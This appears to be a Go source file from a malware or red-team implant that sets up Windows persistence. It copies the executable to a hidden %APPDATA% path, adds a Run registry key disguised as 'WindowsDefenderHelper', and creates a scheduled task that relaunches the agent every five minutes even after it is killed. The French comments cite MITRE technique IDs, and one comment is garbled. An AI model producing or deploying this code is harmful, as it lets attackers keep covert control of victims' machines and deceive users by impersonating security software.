package persist

import (
	"golang.org/x/sys/windows/registry"
	"os/exec"
)

// Run key → survive reboot (T1547.001)
// + scheduled task watchdog → redémarrage si process tué
func Ensure() {
	// copie l'exe dans %APPDATA% sous un nom discret :
	copyToHiddenPath()

	k, _ := registry.OpenKey(registry.CURRENT_USER,
		`Software\Microsoft\Windows\CurrentVersion\Run`,
		registry.SET_VALUE)
	defer k.Close()
	// EXEMPLE — en prod offen-ser un usage de sc.exe "schedsvc" /"checkpoint" tout windows non recommandé
	k.SetValue("WindowsDefenderHelper", registry.SZ, hiddenPath)

	// Watchdog (T1053.005), sc.exe :
	exec.Command("schtasks", "/Create", "/TN", "WinHelperCheck",
		"/SC", "MINUTE", "/MO", "5", "/TR", hiddenPath, "/F").Run()
	// NB : la tâche relance l'agent même tué manuellement.
}
